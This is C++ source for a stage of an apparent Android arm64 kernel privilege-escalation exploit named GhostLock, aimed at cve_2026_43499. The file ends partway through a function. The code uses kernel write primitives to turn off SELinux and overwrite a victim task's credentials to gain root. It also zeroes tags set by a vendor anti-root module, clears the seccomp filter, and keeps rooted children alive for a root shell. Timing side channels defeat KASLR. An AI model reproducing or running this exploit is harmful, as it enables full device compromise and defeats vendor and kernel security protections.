/*
 * GhostLock — cve_2026_43499 backend procedure (Batch 4, D1=B).
 *
 * The setup stage, the W1-W3 step sequence and the shared write/retry
 * primitives moved out of the retired ExploitProcedure. The middleware policy
 * is a template parameter: route hooks are direct static calls on `Middleware`
 * (Batch 4 review P1-B), so the catalogued middleware each instantiate their
 * own backend code. The body is otherwise unchanged: same statements, same
 * order, same log text.
 */

#include "session/backend/cve_2026_43499_backend.hpp"

#include "attack/ops.hpp"
#include "common.h"
#include "kernel/target.h"
#include "kernelsnitch/utils.h"
#include "profile/macros.h"
#include "race/threads.hpp"
#include "route/route_api.hpp"
#include "route/route_middleware.hpp"
#include "route/route_policy.hpp"
#include "session/handoff_probe.hpp"
#include "session/victim_process.hpp"
#include "support/trial_log.hpp"
#include "support/decls.hpp"
#include "support/fatal_error.hpp"
#include "support/run_state.hpp"

#include <sys/mman.h>
#include <unistd.h>

#include <array>
#include <cstdint>
#include <cstdlib>
#include <cstring>
#include <signal.h>
#include <setjmp.h>
#include <optional>
#include <string_view>
#include <utility>

namespace ghostlock::route {
    extern uintptr_t g_slide_tree_target;
    extern uintptr_t g_slide_pi_target;
}

namespace ghostlock::session::backend {
    namespace {
        /* Shared write/retry sequence. */
        template <class M>
        Status retry_write_stage(
            ExploitSession &session,
            const char *stage,
            uintptr_t target,
            int32_t mode,
            uint32_t attempts,
            useconds_t settle_usec,
            write_stage_verify_fn verify,
            void *context,
            int32_t leaf) {

            /* no attempt can move a target that is wrong by construction, and the
             * stage belongs in the log with the address rather than the route.
             * pass5: classify + range check replaces the bare direct-map check —
             * image/sprayed/proof-covered targets pass, an unproven direct-map
             * target aborts the stage here without ever issuing a write. */
            const attack::WriteTargetVerdict verdict = session.classify_write(
                target, sizeof(uint64_t), session.write_proof);
            if (!verdict.allowed) {
                pr_warning("%s mode=abort va=%016zx class=%s reason=%s\n",
                           stage, (size_t) target, verdict.klass, verdict.reason);
                return false;
            }

            const auto request = memory::WriteRequest::make(target, static_cast<memory::WriteMode>(mode), leaf != 0);

            /* pass6.2: stage banners (owner addendum item 1). */
            auto stage_end = [](const char *stage_name, const char *outcome) {
                char stage_tag[96];
                snprintf(stage_tag, sizeof(stage_tag), "%s.end.%s", stage_name,
                         outcome);
                support::trial_stage(stage_tag);
            };

            for (uint32_t attempt = 1; attempt <= attempts; attempt++) {
                pr_info("%s attempt %u/%u\n", stage, attempt, attempts);
                /* pass6.2: stage banners (owner addendum item 1) - the last
                 * STAGE line of a crashed trial localizes the death point. */
                {
                    char stage_tag[96];
                    snprintf(stage_tag, sizeof(stage_tag), "%s.attempt%u.begin",
                             stage, attempt);
                    support::trial_stage(stage_tag);
                }

                /* the previous attempt's write can land after its verify read; check
                 * before paying for another heap spray. pass12 (PR#960 fix 3):
                 * a negative result is terminal - the verified object (W2's
                 * victim task) is gone, so another write through it would be a
                 * use-after-free. */
                if (attempt > 1) {
                    const int32_t previous = verify(context);
                    if (previous > 0) {
                        stage_end(stage, "verified_early");
                        return true;
                    }
                    if (previous < 0) return false;
                }
                if (attempt == 1) {
                    attack::slab_drain();
                }
                if (static_cast<memory::WriteMode>(mode) == memory::WriteMode::Credential) {
                    if (!M::w2_fast_repair_prebuild(session)) return false;
                }
                Status routed = Cve2026_43499Policy::template attack_write<M>(session, request, stage);
                if (!routed) {
                    support::discard_prebuilt_page();
                    pr_warning("%s attempt %u route failed; backing off\n", stage, attempt);
                    usleep(100000);
                    continue;
                }
                if (static_cast<memory::WriteMode>(mode) == memory::WriteMode::Credential) {
                    if (!M::w2_fast_repair_activate(session)) {
                        stage_end(stage, "fast_repair_failed");
                        return false;
                    }
                }
                if (settle_usec) usleep(settle_usec);
                const int32_t verified = verify(context);
                if (verified > 0) {
                    stage_end(stage, "verified");
                    return true;
                }
                if (verified < 0) return false;
                usleep(50000);
            }
            /* the last write can land after its verify read */
            {
                /* pass12 (PR#960 fix 3): only a positive verify succeeds; a
                 * negative result stays terminal (never "exhausted"). */
                const int32_t late = verify(context);
                const bool done = late > 0;
                stage_end(stage, done ? "verified_late"
                                      : (late < 0 ? "terminal" : "exhausted"));
                return done;
            }
        }

        /* W3 chain retry: park the previous rooted child on its command pipe so the
         * late-load stage can still start a root shell from it. */
        void park_retry_child(ExploitSession &session, VictimChain &chain,
                              const uint32_t round, const uint32_t chain_rounds) {
            victim::VictimContext &pipes = session.victim;
            pr_warning("W3 chain retry %u/%u: parking rooted child\n",
                       round, chain_rounds);
            if (chain.child_alive && pipes.child() > 0) {
                write(pipes.cmd_write.get(), "P", 1);
                usleep(50000);
                session.parked_victim = pipes.release_child();
                session.parked_victim_cmd = std::move(pipes.cmd_write);
            } else {
                pipes.cmd_write.reset();
            }
            pipes.uid_read.reset();
            chain.child_alive = 1;
            chain.seccomp_ok = 0;
        }

        /* pass5: the intended struct region for every child_task-derived write
         * target (W2 cred, VR tagA/tagB, W3 flags/comm/seccomp). Every such
         * target is child_task + a compile-time/profile-known offset, or the
         * leaf-direction child_task - 8 arm, so coverage is exact arithmetic:
         * [child_task - 0x10, child_task + max known offset + 0x40). An
         * unresolvable leak yields an empty proof and everything rejects. */
        attack::WriteTargetProof victim_task_region(uintptr_t child_task) noexcept {
            if (child_task < 0x10) return {};
            uintptr_t max_off = sizeof(uint64_t);
            const uintptr_t offsets[] = {
                static_cast<uintptr_t>(ghostlock::profile::task_cred_off()),
                static_cast<uintptr_t>(ghostlock::profile::task_seccomp_off()),
                static_cast<uintptr_t>(ghostlock::profile::task_comm_off()),
                static_cast<uintptr_t>(kernel::TASK_THREAD_INFO_FLAGS_OFF),
                static_cast<uintptr_t>(VR_TAG_B_OFF),
            };
            for (const uintptr_t off : offsets) {
                if (off > max_off) max_off = off;
            }
            return {child_task - 0x10, 0x10 + max_off + 0x40};
        }

        /* pass5 UNWIND (H-B): after the W1 route's PI workers have joined, the
         * race futex words can be left holding kernel PI state — the owner
         * thread exits still holding chain_futex (threads.cpp owner tail never
         * unlocks it) and target_futex stays locked under GL_KEEP_LOCK. The
         * escalation stage must not start on that residual state: restore all
         * three words to 0, their pre-exploit state. FUTEX_UNLOCK_PI on a dead
         * owner is the kernel's own fixup path and clears the word; a word that
         * will not read back 0 (live or recycled owner => -EPERM) means the
         * kernel state is not provably self-consistent, and the caller must
         * skip the escalation stage instead of proceeding. */
        bool unwind_pi_state(ExploitSession &session) noexcept {
            struct FutexWord {
                const char *name;
                uint32_t *word;
            };
            const FutexWord words[] = {
                {"wait_futex", &session.race.wait_futex},
                {"target_futex", &session.race.target_futex},
                {"chain_futex", &session.race.chain_futex},
            };
            bool restored = true;
            for (const FutexWord &fw : words) {
                uint32_t before = *fw.word;
                uint32_t after = before;
                if (before != 0) {
                    if (strcmp(fw.name, "target_futex") == 0 &&
                        getenv("GL_KEEP_LOCK")) {
                        pr_warning("unwind GL_KEEP_LOCK override "
                                   "futex=target_futex: restoring 0\n");
                    }
                    errno = 0;
                    const long ret = support::futex_op(fw.word, FUTEX_UNLOCK_PI, 0,
                                                       nullptr, nullptr, 0);
                    after = *fw.word;
                    pr_info("unwind futex=%s before=%u ret=%ld errno=%d after=%u\n",
                            fw.name, before, ret, errno, after);
                } else {
                    pr_info("unwind futex=%s before=0 clean=1\n", fw.name);
                }
                if (after != 0) {
                    pr_warning("unwind futex=%s stuck word=%u mode=abort "
                               "reason=pi-word-not-restorable\n",
                               fw.name, after);
                    restored = false;
                }
            }
            return restored;
        }

        /* Spawn one victim, clear the vivo tag (when built) and write the credential.
         * Retry means the perf leak missed and the chain should respawn. */
        template <class M>
        VictimRound w2(ExploitSession &session, VictimChain &chain,
                       victim::w2_stage_context &w2_context,
                       uintptr_t &child_task) {
            victim::VictimContext &pipes = session.victim;
            int32_t &child_alive = chain.child_alive;

            const auto spawned = victim::spawn_victim(pipes);
            if (!spawned) {
                pr_warning("fork failed\n");
                return VictimRound::Failed;
            }
            child_task = spawned->task;
            attack::timer_mark("perf_find_task done");

            if (!child_task) {
                /* nothing rooted yet; safe to kill and burn a round */
                pr_warning("perf leak did not reproduce; retrying next round\n");
                const pid_t unrooted = pipes.release_child();
                if (unrooted > 0) {
                    kill(-unrooted, SIGKILL);
                    waitpid(unrooted, nullptr, 0);
                }

                child_alive = 0;
                pipes.cmd_write.reset();
                pipes.uid_read.reset();
                return VictimRound::Retry;
            }

            pr_info("child_pid=%d child_task=0x%016zx\n", pipes.child(), child_task);
            /* pass5: every W2/VR/W3 target is child_task-derived — arm the
             * intended struct-region proof for the write funnels and the
             * select deposit while this child is the live write subject. */
            session.write_proof = victim_task_region(child_task);
            /* ------------------------------------------------------------------
         * vivo vr.ko anti-root per-task bypass (ported from root.c)
         * ------------------------------------------------------------------
         * Always compiled: the /proc/modules probe below decides at runtime
         * whether the writes run. The tag-B offset is overridable at build time
         * (profile/macros.h), not gated by a define.
         *
         * vr.ko tags every app-origin task at fork/clone time. When the task
         * later holds euid 0, the sys_exit tracepoint probe kills it. We must
         * strip the tag BEFORE W2 verify runs the child's getuid().
         *
         * This exploit primitive is 64-bit granular, so:
         *   – task+0x00 (thread_info.flags) covers tag A at +0x06 and also
         *     clears the syscall-tracepoint bit (0x400). This takes the task
         *     off the sys_exit slow-path immediately.
         *   – tag B is at +0x2c. We align down to 8 bytes (0x28) and zero the
         *     whole word. VERIFY ON-DEVICE that zeroing bytes 0x28-0x2f is
         *     safe on your 6.1.145 kernel; if not, comment out the tagB write.
         * ------------------------------------------------------------------ */
            support::run_state::enter("w2b");
            {
                static int32_t vr_needed = -1;
                if (vr_needed < 0) {
                    vr_needed = 1; /* /proc/modules unreadable: assume loaded */
                    if (FILE *m = fopen("/proc/modules", "r")) {
                        auto close_modules = ghostlock::support::make_scope_exit(
                            [m]() noexcept { fclose(m); });
                        std::array<char, 256> mod{};
                        vr_needed = 0;
                        while (fgets(mod.data(), static_cast<int32_t>(mod.size()), m)) {
                            const std::string_view line(mod.data());
                            /* strncasecmp(mod, "vr", 2): a case-insensitive prefix,
                             * then the module-name separator. */
                            const bool vr_prefix =
                                    line.size() >= 2 &&
                                    (line[0] == 'v' || line[0] == 'V') &&
                                    (line[1] == 'r' || line[1] == 'R');
                            if (vr_prefix && line.size() > 2 &&
                                (line[2] == ' ' || line[2] == '_')) {
                                vr_needed = 1;
                                break;
                            }
                        }
                    }
                    pr_info("vr.ko %s\n", vr_needed
                            ? "loaded; clearing tags"
                            : "not loaded; skipping tag clear");
                }

                int32_t vr_ok = 1;
                if (vr_needed) {
                    /* 1) Clear thread_info.flags word (covers tag A + tracepoint bit) */
                    const memory::WriteRequest flags_request = memory::WriteRequest::make(
                        child_task + kernel::TASK_THREAD_INFO_FLAGS_OFF, memory::WriteMode::Zero, 1);
                    vr_ok &= Cve2026_43499Policy::template attack_write<M>(session, flags_request, "VR: flags+tagA");

                    /* 2) Clear tag B (64-bit aligned down). Belt-and-suspenders. */
                    if (vr_ok) {
                        uintptr_t tagb_align = (child_task + VR_TAG_B_OFF) & ~7ULL;
                        const memory::WriteRequest tagb_request =
                                memory::WriteRequest::make(tagb_align, memory::WriteMode::Zero, 1);
                        vr_ok &= Cve2026_43499Policy::template attack_write<M>(session, tagb_request, "VR: tagB");
                    }

                    if (vr_ok) {
                        pr_success("VR.ko per-task tags cleared\n");
                    } else {
                        pr_warning("VR.ko tag clear failed; child may be killed during W2 verify\n");
                    }
                }
            }
            support::run_state::complete("w2b");

            support::run_state::enter("w2a");
            Status got_root = retry_write_stage<M>(
                session, "W2: cred", child_task + ghostlock::profile::task_cred_off(), 2,
                g_exploit_session.profile.w2_attempts(),
                g_exploit_session.profile.w2_settle_us(),
                victim::verify_w2_stage, &w2_context, 0);
            if (!got_root) {
                /* pass12 (PR#960 fix 3): a terminal verify may have reaped the
                 * victim (child() == -1); never write to or wait on a dead fd. */
                if (pipes.child() > 0) {
                    write(pipes.cmd_write.get(), "X", 1);
                }
                pipes.cmd_write.reset();
                pipes.uid_read.reset();
                pr_warning("W2 failed after %u rounds\n",
                           g_exploit_session.profile.w2_attempts());
                if (pipes.child() > 0) {
                    waitpid(pipes.child(), nullptr, WNOHANG);
                }
                return VictimRound::Failed;
            }
            support::run_state::complete("w2a");
            chain.ever_rooted = 1;
            /* rooted children never exit; chain failures park (P) */
            return VictimRound::Rooted;
        }

        /* Clear TIF_SECCOMP and seccomp.mode on the rooted child. Returns true when the
         * child probe reports a filter-free fork. */
        template <class M>
        bool w3(ExploitSession &session, VictimChain &chain,
                victim::w2_stage_context &w2_context,
                uintptr_t child_task) {
            victim::VictimContext &pipes = session.victim;
            int32_t &child_alive = chain.child_alive;
            int32_t &seccomp_ok = chain.seccomp_ok;
            /* pass5: W3 targets are child_task-derived; re-arm the region proof
             * (a chain round may have respawned the child since W2 set it). */
            session.write_proof = victim_task_region(child_task);

            /* W3: clear the child's seccomp filter for the independent root shell
         * (adb/shell skips). fork() re-arms TIF_SECCOMP while mode != 0, so mode
         * must be zeroed too; do both writes back-to-back with one probe
         * (real finit_module calls trip vendor root guards).
         * tcp stamps *(target) exactly, so aim straight at thread_info.flags
         * (task+0) / seccomp.mode; only the pselect fallback needs the comm
         * probe to tell [target] from [target+8]. */
            if (!attack::process_has_seccomp()) {
                pr_success("no app seccomp filter (adb/shell flow); skipping W3\n");
                seccomp_ok = 1;
                return true;
            }

            constexpr bool exact_target = M::w3_exact_target;
            victim::w3_stage_context w3_context = {
                .pipes = pipes,
                .leaf_to_target8 = !exact_target,
            };
            if (!exact_target) {
                support::run_state::enter("w3a");
                Status dir_ok = retry_write_stage<M>(
                    session, "W3-0: leaf dir", child_task + ghostlock::profile::task_comm_off(), 1, 4, 50000,
                    victim::verify_leaf_dir_stage, &w3_context, 1);
                if (!dir_ok) {
                    /* U01/S14: upstream retires the child instead of guessing the leaf
                 * direction and blind-writing the task neighbour. Returning false
                 * hands control back to the W2/W3 chain, which parks this child and
                 * spawns a fresh one for the next round. */
                    pr_warning("W3 leaf direction probe failed; retiring child\n");
                    return false;
                }
                support::run_state::complete("w3a");
            } else {
                support::run_state::complete("w3a");
            }

            uintptr_t flags_target = w3_context.leaf_to_target8
                                         ? child_task - 8
                                         : child_task + kernel::TASK_THREAD_INFO_FLAGS_OFF;
            uintptr_t mode_target = w3_context.leaf_to_target8
                                        ? child_task + ghostlock::profile::task_seccomp_off() - 8
                                        : child_task + ghostlock::profile::task_seccomp_off();

            /* pass5: validate both W3 targets once, up front — a reject aborts
             * the stage here instead of burning attempts on writes that must
             * never be issued. */
            for (const uintptr_t t : {flags_target, mode_target}) {
                const attack::WriteTargetVerdict verdict =
                        session.classify_write(t, sizeof(uint64_t), session.write_proof);
                if (!verdict.allowed) {
                    pr_warning("W3 mode=abort va=%016zx class=%s reason=%s\n",
                               (size_t) t, verdict.klass, verdict.reason);
                    return false;
                }
            }

            uint32_t w3_attempts = g_exploit_session.profile.w3_attempts();
            for (uint32_t attempt = 1; attempt <= w3_attempts; attempt++) {
                pr_info("W3: TIF_SECCOMP+mode attempt %u/%u\n", attempt, w3_attempts);
                if (attempt == 1) attack::slab_drain();
                support::run_state::enter("w3b");
                const memory::WriteRequest flags_request =
                        memory::WriteRequest::make(flags_target, memory::WriteMode::Zero, 1);
                Status routed = Cve2026_43499Policy::template attack_write<M>(session, flags_request, "W3: TIF_SECCOMP");
                if (!routed) {
                    pr_warning("W3 attempt %u route failed; backing off\n", attempt);
                    usleep(100000);
                    continue;
                }
                support::run_state::complete("w3b");
                usleep(g_exploit_session.profile.w3_settle_us());
                support::run_state::enter("w3c");
                const memory::WriteRequest mode_request =
                        memory::WriteRequest::make(mode_target, memory::WriteMode::Zero, 1);
                routed = Cve2026_43499Policy::template attack_write<M>(session, mode_request, "W3: seccomp mode");
                if (!routed) {
                    pr_warning("W3 attempt %d mode route failed; backing off\n", attempt);
                    usleep(100000);
                    continue;
                }
                support::run_state::complete("w3c");
                usleep(g_exploit_session.profile.w3_settle_us());
                int32_t st = 0;
                if (waitpid(pipes.child(), &st, WNOHANG) == pipes.child()) {
                    pr_warning("W3 lost the child (status=0x%x); chain will retry\n", st);
                    pipes.mark_child_exited();
                    child_alive = 0;
                    break;
                }
                if (victim::verify_seccomp_probe_stage(&w2_context)) {
                    seccomp_ok = 1;
                    break;
                }
                usleep(g_exploit_session.profile.w3_settle_us());
            }

            if (!seccomp_ok) {
                pr_warning("W3 seccomp clear failed; ksud late-load will likely stay blocked\n");
                return false;
            }
            pr_success("child seccomp fully bypassed (forked workers run filter-free)\n");
            return true;
        }

        /* W1b: the non-resident multicast middleware repairs its private scratch
         * page before W2. The body stays here because it calls the shared write
         * primitive; whether it is needed is a capability of the middleware. */
        template <class M>
        bool w1_scratch_repair(ExploitSession &session) {
            if constexpr (!M::multicast) {
                return true;
            } else {
                const profile::MulticastWaiterLayout mcast = session.profile.multicast_layout();
                const uintptr_t w1_scratch_poison =
                        (session.heap.current.base) + mcast.buffer_size.value_or(0);
                if (!support::quarantine_reclaim_sockets()) {
                    pr_warning("W1 scratch page quarantine failed\n");
                    return false;
                }
                int32_t repaired = 0;
                const uint32_t repair_attempts =
                        g_exploit_session.profile.w1_scratch_repair_attempts();
                for (uint32_t repair_try = 1; repair_try <= repair_attempts; repair_try++) {
                    pr_info("W1b: private scratch repair attempt %u/%u\n",
                            repair_try, repair_attempts);
                    const memory::WriteRequest scratch_repair = memory::WriteRequest::make(
                        w1_scratch_poison, memory::WriteMode::Zero, 1);
                    if (Cve2026_43499Policy::template attack_write<M>(
                            session, scratch_repair, "W1b: private scratch repair")) {
                        repaired = 1;
                        break;
                    }
                    usleep(50000);
                }
                if (repaired) {
                    pr_success("private scratch repaired; releasing quarantine\n");
                    support::release_quarantined_reclaim_sockets();
                    return true;
                }
                pr_warning("private scratch repair failed; keeping page quarantined\n");
                return false;
            }
        }

        /* arm64 prefetch timing: a PRFM to a mapped kernel VA retires faster than
         * to an unmapped one. Scans the KASLR image window (link base ..
         * KIMAGE_TEXT_BASE) and returns the lowest-latency 2MB slot. */
        /* A mapped address fills the TLB on the first PRFM, so the rest of the
         * loop is cheap; an unmapped one walks the tables every time. The loop
         * makes the difference far larger than the counter granularity. */
        static uint64_t slide_prefetch_once(uintptr_t addr) {
            uint64_t t0, t1;
            __asm__ volatile ("isb; mrs %0, cntvct_el0" : "=r"(t0));
            __asm__ volatile ("prfm pldl1keep, [%0]" :: "r" (addr));
            __asm__ volatile ("dsb sy; isb; mrs %0, cntvct_el0" : "=r"(t1));
            return t1 - t0;
        }

        static void slide_prefetch_dbg(uintptr_t a) {
            uint64_t t[128];
            for (int32_t i = 0; i < 128; i++) t[i] = slide_prefetch_once(a);
            for (int32_t i = 1; i < 128; i++)
                for (int32_t j = i; j > 0 && t[j - 1] > t[j]; j--) {
                    const uint64_t x = t[j]; t[j] = t[j - 1]; t[j - 1] = x;
                }
            pr_info("PREFDBG %016zx min=%llu p25=%llu med=%llu p75=%llu max=%llu\n",
                    (size_t) a, (unsigned long long) t[0], (unsigned long long) t[32],
                    (unsigned long long) t[64], (unsigned long long) t[96],
                    (unsigned long long) t[127]);
        }

        static uintptr_t slide_prefetch_scan() {
            /* virtual slide window: link base -> KIMAGE_TEXT_BASE, 2MB steps */
            const uintptr_t lo = kernel::KIMAGE_TEXT_BASE - 0x70000000ULL;
            const uintptr_t hi = kernel::KIMAGE_TEXT_BASE;
            uintptr_t best = 0;
            uint64_t best_score = ~0ULL;
            for (uintptr_t a = lo; a < hi; a += 0x200000ULL) {
                uint64_t min = ~0ULL;
                for (int32_t i = 0; i < 5; i++) {
                    const uint64_t t = slide_prefetch_once(a);
                    if (t < min) min = t;
                }
                if (min < best_score) {
                    best_score = min;
                    best = a;
                    pr_info("slide prefetch lead %016zx score=%llu\n",
                            (size_t) a, (unsigned long long) min);
                }
            }
            pr_success("slide prefetch best=%016zx score=%llu (link=%016zx max=%016zx)\n",
                       (size_t) best, (unsigned long long) best_score,
                       (size_t) lo, (size_t) hi);
            return best;
        }

        /* Fresh read-only anonymous mapping; non-zero means empty_zero_page was
         * overwritten by the write primitive. */
        static bool zero_page_is_poisoned() {
            void *p = mmap(nullptr, 4096, PROT_READ, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
            if (p == MAP_FAILED) return false;
            const uint64_t v = *static_cast<volatile uint64_t *>(p);
            munmap(p, 4096);
            return v != 0;
        }

        /* EL0 fault-path timing (kasld arm64_tlb_fault_timing): a store to a
         * mapped kernel address raises a permission fault after the walk, an
         * unmapped one aborts early. Minimum over a run; clock_gettime only. */
        static sigjmp_buf g_tlb_jb;

        static void tlb_on_fault(int) { siglongjmp(g_tlb_jb, 1); }

        static double tlb_now_ns() {
            struct timespec t;
            clock_gettime(CLOCK_MONOTONIC, &t);
            return static_cast<double>(t.tv_sec) * 1e9 +
                   static_cast<double>(t.tv_nsec);
        }

        static double tlb_probe(uintptr_t addr, int32_t iters) {
            volatile unsigned char *p = reinterpret_cast<volatile unsigned char *>(addr);
            volatile double best = 0.0;
            for (int32_t i = 0; i < iters; i++) {
                const double t0 = tlb_now_ns();
                if (sigsetjmp(g_tlb_jb, 1) == 0) {
                    *p = 'k';
                    (void) (*p + 1);
                }
                const double t1 = tlb_now_ns();
                if (i == 0 || t1 - t0 < best) best = t1 - t0;
            }
            return best;
        }

        static void tlb_dbg(const char *spec) {
            const uintptr_t a = strtoull(spec, nullptr, 16);
            struct sigaction sa{};
            sa.sa_handler = tlb_on_fault;
            sa.sa_flags = SA_NODEFER;
            sigaction(SIGSEGV, &sa, nullptr);
            cpu_set_t set;
            CPU_ZERO(&set);
            CPU_SET(0, &set);
            sched_setaffinity(0, sizeof(set), &set);
            for (int32_t rep = 0; rep < 3; rep++) {
                const double un = tlb_probe(0xffffffb000000000ULL, 400);
                const double ca = tlb_probe(a, 400);
                const double lm = tlb_probe(0xffffff8001000000ULL, 400);
                pr_info("TLBDBG unmapped=%.0f cand=%.0f linearmap=%.0f\n",
                        un, ca, lm);
            }
        }

        /* Local probe: sweep candidate kernel_phys_load values with one sprayed
         * page and fire the erase at selinux_state for each. A hit flips
         * /sys/fs/selinux/enforce; misses are harmless. Set GL_SLIDE_SCAN to
         * "<start>:<end>:<step>" (hex, inclusive start). */
        template <class M>
        Status slide_scan(ExploitSession &session, const char *spec) {
            /* pass5: this env-gated diagnostic probes arbitrary candidate VAs
             * by design (GL_SLIDE_SCAN names the range), so arm a
             * whole-direct-map proof for its routes and restore the stage
             * proof on every exit path. */
            session.write_proof = {
                kernel::DIRECT_MAP_BASE,
                kernel::DIRECT_MAP_END - kernel::DIRECT_MAP_BASE};
            auto restore_proof = support::make_scope_exit(
                [&session]() noexcept { session.write_proof = {}; });
            const uintptr_t start = strtoull(spec, nullptr, 16);
            const char *colon = strchr(spec, ':');
            if (!colon) return 0;
            const uintptr_t end = strtoull(colon + 1, nullptr, 16);
            const char *colon2 = strchr(colon + 1, ':');
            if (!colon2) return 0;
            const uintptr_t step = strtoull(colon2 + 1, nullptr, 16);
            if (!step) return 0;

            /* GL_SLIDE_ZERO probes empty_zero_page: a miss lands in late .bss
             * (safe), a hit makes fresh anonymous reads return the written
             * pointer instead of 0. Otherwise probe selinux_state itself. */
            const uintptr_t off =
                    (getenv("GL_SLIDE_ZERO")
                         ? ghostlock::profile::empty_zero_page()
                         : ghostlock::profile::selinux_enforcing()) -
                    kernel::KIMAGE_TEXT_BASE;
            uintptr_t phys_offset = session.addresses.phys_offset;
            const bool virt = getenv("GL_SLIDE_VIRT") != nullptr;
            const uintptr_t vbase_env = getenv("GL_KERNEL_VBASE")
                                                ? strtoull(getenv("GL_KERNEL_VBASE"), nullptr, 16)
                                                : 0;
            auto direct_of = [&](uintptr_t load) {
                if (vbase_env) return static_cast<uintptr_t>(vbase_env + (load - 0xa8000000ULL) + off);
                if (virt) return kernel::KIMAGE_TEXT_BASE + off;
                return (load + off - phys_offset) | kernel::P0_PAGE_OFFSET;
            };

            attack::slab_drain();
            memory::WriteRequest probe = memory::WriteRequest::make(
                direct_of(start), memory::WriteMode::Zero, false);
            (session.heap.current.base) = support::prepare_good_kernel_page(probe);
            if (!(session.heap.current.base)) {
                pr_warning("slide scan: prepare_kernel_page failed\n");
                return 0;
            }
            uintptr_t s0 = start, e0 = end, leak_center = 0;
            if (getenv("GL_SLIDE_LEAK")) {
                /* The leaked page is at PAGE_OFFSET + phys_mm - memstart; assume
                 * the mm slab page is near 0xb8000000 and aim the scan at
                 * image_phys - memstart, widened for the slab's spread. */
                const uintptr_t phys_mm = 0xb8000000ULL;
                phys_offset = phys_mm - ((session.heap.current.base) - kernel::P0_PAGE_OFFSET);
                const uintptr_t c = 0xa8000000ULL - phys_offset;
                /* The image base is 2MB-aligned in physical space, so phase the
                 * grid to that alignment: (candidate + memstart) % 2MB == 0. */
                const uintptr_t align = 0x200000ULL;
                const uintptr_t phase =
                        (align - ((c - 0x2800000ULL + phys_offset) % align)) % align;
                /* walk upward only: a crash means the base is above the probe,
                 * and the last ~1MB below the base is .bss, i.e. safe. */
                if (getenv("GL_SLIDE_DOWN")) {
                    s0 = c + phase - 0x2800000ULL;
                    e0 = c + phase;
                } else {
                    s0 = c + phase;
                    e0 = c + phase + 0x2800000ULL;
                }
                leak_center = 0;
                session.addresses.phys_offset = phys_offset;
                pr_success("slide leak: mm=%016zx memstart=%016zx center=%016zx\n",
                           (size_t) (session.heap.current.base), (size_t) phys_offset,
                           (size_t) c);
            }
            pr_success("slide scan: page=%016zx start=%016zx end=%016zx step=%016zx\n",
                       (size_t) (session.heap.current.base), (size_t) s0,
                       (size_t) e0, (size_t) step);

            const bool down = e0 < s0;
            const uintptr_t zero_off = ghostlock::profile::empty_zero_page() -
                                       kernel::KIMAGE_TEXT_BASE;
            auto zero_of = [&](uintptr_t load) {
                if (vbase_env) return static_cast<uintptr_t>(vbase_env + zero_off);
                return virt ? kernel::KIMAGE_TEXT_BASE + zero_off
                            : ((load + zero_off - phys_offset) | kernel::P0_PAGE_OFFSET);
            };
            /* Two candidates per route: tree -> one, pi -> the other. The oracle
             * alternates, so a hit names exactly one of the pair. */
            const uintptr_t span = down ? s0 - e0 : e0 - s0;
            const uintptr_t half = getenv("GL_SLIDE_SAFE") ? 0 : span / 2;
            for (uintptr_t k = 0; k <= 256; k++) {
                uintptr_t a;
                if (leak_center) {
                    /* nearest-first: 0, -1, +1, -2, +2, ... (2MB grid) */
                    const intptr_t d = (k & 1) ? (intptr_t) ((k + 1) / 2)
                                               : -(intptr_t) (k / 2);
                    a = leak_center + (uintptr_t) (d * (intptr_t) step);
                    if (a < s0 || a > e0) continue;
                } else {
                    a = s0 + (k * step);
                    if (down ? (a > s0 || a < e0) : (a > e0)) break;
                }
                const uintptr_t b = down ? a - half : a + half;
                const bool b_valid = down ? (b >= e0) : (b <= e0);
                const bool safe = getenv("GL_SLIDE_SAFE") != nullptr;
                const bool a_zero = safe || ((a / step) & 1) == 0;
                const uintptr_t zero_c = a_zero ? a : b;
                const uintptr_t enforce_c = a_zero ? b : a;
                /* Safe mode writes only empty_zero_page on both nodes: a hit
                 * then never panics, so the report is never lost to the crash
                 * that selinux_state can cause. */
                route::g_slide_tree_target =
                        safe ? zero_of(a) : zero_of(zero_c);
                route::g_slide_pi_target = safe ? zero_of(a) : direct_of(enforce_c);
                pr_info("SLIDE TRY %016zx,%016zx\n", (size_t) zero_c,
                        (size_t) enforce_c);
                memory::WriteRequest request = memory::WriteRequest::make(
                    direct_of(a), memory::WriteMode::Zero, false);
                if (route::middleware::run_middleware_route(session, request)) {
                    if (zero_page_is_poisoned()) {
                        pr_success("SLIDE HIT kernel_phys_load=%016zx (zero)\n",
                                   (size_t) zero_c);
                        return 1;
                    }
                    if (!getenv("GL_SLIDE_SAFE") && attack::check_selinux_off()) {
                        pr_success("SLIDE HIT kernel_phys_load=%016zx (enforce)\n",
                                   (size_t) enforce_c);
                        return 1;
                    }
                }
                if (!b_valid || getenv("GL_SLIDE_STOP")) break;
            }
            pr_warning("slide scan exhausted\n");
            return 0;
        }

        /* Stage: W1 SELinux plus the middleware-specific scratch / resident repair. */
        template <class M>
        StageResult w1(ExploitSession &session) {
            /* pass5: W1 targets are image anchors (selinux_enforcing, the
             * empty_zero_page lock slot) — no struct-region proof applies, so
             * the write funnels admit them only through the image span. */
            session.write_proof = {};
            /* W1: disable SELinux before task discovery. untrusted_app may not be able
         * to read enforce while it is still enforcing, so attempt W1 regardless. */
            Status selinux_ok = attack::check_selinux_off();
            if (!selinux_ok) {
                if (!attack::enforce_readable()) {
                    pr_warning("SELinux enforce unreadable; assuming enforcing and running W1\n");
                }
                if (const char *dbg = getenv("GL_SLIDE_PREFDBG")) {
                    slide_prefetch_dbg(strtoull(dbg, nullptr, 16));
                    if (session.heap.current.base) {
                        slide_prefetch_dbg(session.heap.current.base);
                        slide_prefetch_dbg(session.heap.current.base + 0x1000);
                    }
                    slide_prefetch_dbg(0xffffffb000000000ULL); /* below PAGE_OFFSET: unmapped */
                    slide_prefetch_dbg(kernel::KIMAGE_TEXT_BASE - 0x10000000ULL);
                }
                if (const char *tb = getenv("GL_TLBDBG")) { tlb_dbg(tb); }
                if (getenv("GL_SLIDE_PREFETCH")) {
                    const uintptr_t va = slide_prefetch_scan();
                    const uintptr_t slide = va - (kernel::KIMAGE_TEXT_BASE - 0x70000000ULL);
                    pr_success("SLIDE PREFETCH candidate va=%016zx slide=%016zx\n",
                               (size_t) va, (size_t) slide);
                    if (getenv("GL_SLIDE_ONLY")) return StageResult::Done;
                }
                if (const char *scan_spec = getenv("GL_SLIDE_SCAN")) {
                    if (slide_scan<M>(session, scan_spec)) return StageResult::Done;
                    if (getenv("GL_SLIDE_ONLY")) return StageResult::Done;
                }
                attack::timer_mark("pre-W1 drain");
